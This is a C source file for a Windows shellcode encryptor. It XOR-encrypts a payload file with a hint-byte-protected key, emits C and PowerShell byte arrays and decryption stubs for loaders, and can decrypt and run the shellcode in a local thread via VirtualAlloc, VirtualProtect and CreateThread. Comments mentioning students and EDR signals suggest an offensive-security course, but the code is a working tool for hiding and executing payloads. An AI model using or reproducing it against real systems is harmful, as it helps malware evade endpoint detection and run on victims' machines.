#include "include/utils.h"
#include "include/crypto.h"
#include "include/terminal.h"
#include "include/banners.h"
#include "include/io.h"

#include <io.h>
#include <fcntl.h>

/* Size of a boolean option flag, including NUL (e.g. "-ps"). */
#define OPTIONAL_ARGUMENT_SIZE (SIZE_T)4

/* First index in argv[] that may hold an optional flag (after key/in/out). */
#define FIRST_OPTION_ARG 4

/* A boolean command-line option. */
typedef struct BOOL_OPTION {
    char Flag[OPTIONAL_ARGUMENT_SIZE];
    BOOL Active;
} OPT, * POPT;

/* Options laid out as an array-addressable struct so they can be iterated. */
typedef struct _OPTIONS_LIST {
    OPT PrintPlainText;
    OPT QuietMode;
    OPT TestPayload;
    OPT CArrayOnly;
    OPT PowerShellOnly;
} OPTIONS_LIST, * POPTIONS_LIST;

#define OPTIONS_COUNT (sizeof(OPTIONS_LIST) / sizeof(OPT))

/*
    Recover the plaintext key by brute-forcing the single XOR byte: find the
    byte that turns EncryptedKey[0] into the known HintByte, then undo the
    position-dependent transform across the whole key.

    Returns a newly allocated key (caller frees), or NULL on alloc failure or
    if no byte reproduces the hint (bounded to 256 tries — never loops forever).
*/
PBYTE DecryptKey(BYTE HintByte, PBYTE EncryptedKey, SIZE_T KeySize) {
    PBYTE OriginalKey = malloc(KeySize);
    if (!OriginalKey) { return NULL; }

    BOOL found = FALSE;
    BYTE KeyByte = 0;
    for (int b = 0; b <= 0xFF; b++) {          /* bounded: BYTE wraps, so iterate ints */
        if ((BYTE)(EncryptedKey[0] ^ (BYTE)b) == HintByte) {
            KeyByte = (BYTE)b;
            found = TRUE;
            break;
        }
    }
    if (!found) { free(OriginalKey); return NULL; }

    for (SIZE_T i = 0; i < KeySize; i++) {
        OriginalKey[i] = (BYTE)((EncryptedKey[i] ^ KeyByte) - i);
    }
    return OriginalKey;
}

/*
    Decrypt key + shellcode and execute locally to validate the payload works.
    Returns TRUE only if the shellcode thread was created and joined.
*/
BOOL TestPayload(PBYTE EncryptedShellcode, PBYTE EncryptedKey, SIZE_T PayloadSize, SIZE_T KeySize, BYTE HintByte) {
    HANDLE hThread = NULL;
    PBYTE  DecryptedKey = NULL;
    DWORD  dwThreadId = 0, dwOldProtection = 0;

    info("Testing payload."); info("Decrypting Key");
    if (!(DecryptedKey = DecryptKey(HintByte, EncryptedKey, KeySize))) {
        error("Failed to decrypt key."); return FALSE;
    }
    info("Key decrypted sucessfully. Decrypting payload.");
    Xor(EncryptedShellcode, PayloadSize, DecryptedKey, KeySize);
    free(DecryptedKey);

    /* Allocate dedicated executable memory and apply W^X: never map RWX.
     * NOTE: the old approach VirtualProtect-ed the malloc() buffer directly,
     * which is wrong -- it flips protection on whole pages that also hold other
     * heap data. A private VirtualAlloc region is the correct, teachable pattern. */
    PVOID pExec = VirtualAlloc(NULL, PayloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pExec) { apierror("VirtualAlloc"); return FALSE; }
    memcpy(pExec, EncryptedShellcode, PayloadSize);

    /* RW -> RX: executable but no longer writable. An RX flip on a private,
     * unbacked region is itself an EDR signal -- discuss with students. */
    if (!VirtualProtect(pExec, PayloadSize, PAGE_EXECUTE_READ, &dwOldProtection)) {
        apierror("VirtualProtect"); VirtualFree(pExec, 0, MEM_RELEASE); return FALSE;
    }

    info("Decrypted payload. Executing payload in local thread.");
    if (!(hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)pExec, NULL, 0, &dwThreadId))) {
        apierror("CreateThread"); VirtualFree(pExec, 0, MEM_RELEASE); return FALSE;
    }
    info("Created thread %ld. Waiting for it to finish...", dwThreadId);
    fflush(stdout);                             /* keep output if the payload crashes */

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFree(pExec, 0, MEM_RELEASE);
    info("Shellcode completed execution in style!");
    return TRUE;
}

/*
    Parse optional flags (argv[FIRST_OPTION_ARG..]) and set the matching option
    Active. Each argument is matched against a fresh scan of the option list.
*/
VOID SetOptionalArguments(POPTIONS_LIST pOptionsList, INT argc, CHAR* argv[]) {
    for (int i = FIRST_OPTION_ARG; i < argc; i++) {
        if (strlen(argv[i]) >= OPTIONAL_ARGUMENT_SIZE) { continue; }

        POPT opt = (POPT)pOptionsList;          /* reset to first option per argument */
        for (SIZE_T j = 0; j < OPTIONS_COUNT; j++, opt++) {
            if (strcmp(opt->Flag, argv[i]) == 0) {
                opt->Active = TRUE;
                break;
            }
        }
    }
}

int main(int argc, char* argv[]) {
    SetConsoleOutputCP(CP_UTF8);                 /* render the banner's box-drawing/Ø glyphs */

    /* When stdout is redirected (file/pipe), text mode makes the CRT scan every
     * dumped byte looking for '\n' to expand into "\r\n" -- ~140 ms per 45 MB.
     * Binary mode skips that scan; an interactive console keeps text mode. */
    DWORD ConsoleMode;
    if (!GetConsoleMode(GetStdHandle(STD_OUTPUT_HANDLE), &ConsoleMode)) {
        _setmode(_fileno(stdout), _O_BINARY);
    }
    setvbuf(stdout, NULL, _IOFBF, 1 << 20);      /* one big buffer for multi-MB hex dumps */
    printf("%s", Banner);                        /* never pass fixed text as a format string */

    if (argc < 4) {
        printf("%s", Usage);
        return -1;
    }

    OPTIONS_LIST OptList = {
        .PrintPlainText  = { "-p",  FALSE },    /* print plaintext key & shellcode  */
        .QuietMode       = { "-q",  FALSE },    /* suppress shellcode output        */
        .TestPayload     = { "-t",  FALSE },    /* execute payload locally          */
        .CArrayOnly      = { "-c",  FALSE },    /* emit only the C array            */
        .PowerShellOnly  = { "-ps", FALSE },    /* emit only the PowerShell array   */
    };

    if (argc >= 5) {
        SetOptionalArguments(&OptList, argc, argv);
    }

    /* Default is both output formats; -c / -ps narrow it to one. */
    BOOL ShowBoth = !OptList.CArrayOnly.Active && !OptList.PowerShellOnly.Active;
    BOOL ShowCArray = ShowBoth || OptList.CArrayOnly.Active;
    BOOL ShowPowerShell = ShowBoth || OptList.PowerShellOnly.Active;

    /* argv[1] is either "gen-NNNN" (generate a key) or the literal key to use. */
    CHAR*  KeyCommand       = argv[1];
    SIZE_T KeyCommandLength = strlen(KeyCommand);
    LPCSTR lpShellcodeFile  = argv[2];
    LPCSTR lpOutFileName    = argv[3];

    BYTE   HintByte   = (BYTE)KeyCommand[0];    /* default: first byte of a user key */
    BYTE   KeyByte    = 0;
    PBYTE  EncryptedKey = NULL, OriginalKey = NULL, EncryptedShellcode = NULL;
    SIZE_T KeySize    = 0;
    BOOL   GenKey     = FALSE;
    PVOID  pShellcode = NULL;
    SIZE_T ShellcodeSize = 0;
    int    rc = -1;

    /* Detect the "gen" prefix (case-insensitive) without mutating KeyCommand. */
    CHAR Command[4] = { 0 };
    for (int i = 0; i < 3 && KeyCommand[i]; i++) { Command[i] = (CHAR)tolower((unsigned char)KeyCommand[i]); }

    if (strcmp(Command, "gen") == 0) {
        GenKey = TRUE;

        if (KeyCommandLength > 8) {
            error("Key command out of bounds. Use a 4-digit size, e.g. gen-32, gen-128, gen-1024");
            return -1;
        }

        /* Digits after "gen-" set the key size, e.g. gen-1234 -> 1234. */
        CHAR KeySizeCommand[5] = { 0 };
        for (int i = 0; i < 4 && KeyCommand[4 + i]; i++) { KeySizeCommand[i] = KeyCommand[4 + i]; }
        KeySize = (SIZE_T)atoi(KeySizeCommand);
        if (KeySize == 0) { error("Invalid key size."); return -1; }
        info("Key generation command received. A key of %zu bytes will be created.", KeySize);

        OriginalKey = (PBYTE)malloc(KeySize);
        if (!OriginalKey) { error("Failed to allocate %zu bytes for key.", KeySize); return -1; }

        srand((unsigned int)GetTickCount());   /* seed; msvcrt kernel32 has no GetTickCount64 */
        HintByte = (BYTE)(rand() % 0x100);       /* full 0x00..0xFF range */
        CreateEncryptedKey(HintByte, KeySize, &EncryptedKey, &OriginalKey);
        if (!EncryptedKey) { error("Failed to allocate encrypted key."); goto cleanup; }
        info("Encrypted %zu byte key. Hint byte is 0x%0.2X", KeySize, HintByte);
    } else {
        info("%s will be used as the encryption key. Key is %zu bytes. Hint byte is 0x%0.2X",
             KeyCommand, KeyCommandLength, HintByte);
        if (!(EncryptedKey = EncryptKey(KeyCommand, KeyCommandLength, &KeyByte))) {
            error("Failed to encrypt key."); return -1;
        }
        info("Encrypted key with byte 0x%0.2X.", KeyByte);
        OriginalKey = (PBYTE)KeyCommand;        /* borrowed: argv, not freed */
        KeySize = KeyCommandLength;
    }

    if (!(pShellcode = ReadFileContents(lpShellcodeFile, &ShellcodeSize))) { goto cleanup; }

    if (!(EncryptedShellcode = malloc(ShellcodeSize))) {
        error("Failed to allocate a buffer for the shellcode."); goto cleanup;
    }
    memcpy(EncryptedShellcode, pShellcode, ShellcodeSize);
    Xor(EncryptedShellcode, ShellcodeSize, OriginalKey, KeySize);
    info("Encrypted %zu bytes of shellcode with %zu byte key", ShellcodeSize, KeySize);

    if (WriteFileContents(lpOutFileName, EncryptedShellcode, ShellcodeSize)) {
        info("Wrote encrypted shellcode to %s", lpOutFileName);
    }
    if (WriteFileContents("Key.bin", EncryptedKey, KeySize)) {
        info("Wrote key to Key.bin");
    }

    info("Displaying payload components.");
    if (OptList.PrintPlainText.Active) {
        printf("\n<><><><><><><><><><><><><><><><><><> Plaintext Components <><><><><><><><><><><><><><><><><><>\n");
        PrintHexArray(OriginalKey, KeySize, "key");
        if (!OptList.QuietMode.Active && ShowCArray) {
            PrintHexArray(pShellcode, ShellcodeSize, "shellcode");
        }
    }
    printf("\n<><><><><><><><><><><><><><><><><><> Encrypted Components <><><><><><><><><><><><><><><><><><>");
    PrintHexArray(EncryptedKey, KeySize, "key");
    if (!OptList.QuietMode.Active) {
        if (ShowCArray) { PrintHexArray(EncryptedShellcode, ShellcodeSize, "shellcode"); }
        if (ShowPowerShell) { PrintShellcodePowerShell(EncryptedShellcode, ShellcodeSize); }
    }

    printf("\n");
    printf(KeyDecryptionFunction, KeySize, HintByte);
    printf("\n");
    printf(XorFunction, ShellcodeSize, KeySize);
    printf("\n");

    if (OptList.TestPayload.Active) {
        TestPayload(EncryptedShellcode, EncryptedKey, ShellcodeSize, KeySize, HintByte);
    }

    rc = 0;

cleanup:
    free(EncryptedShellcode);
    free(EncryptedKey);
    if (GenKey) { free(OriginalKey); }          /* in the user-key path this is argv */
    return rc;
}
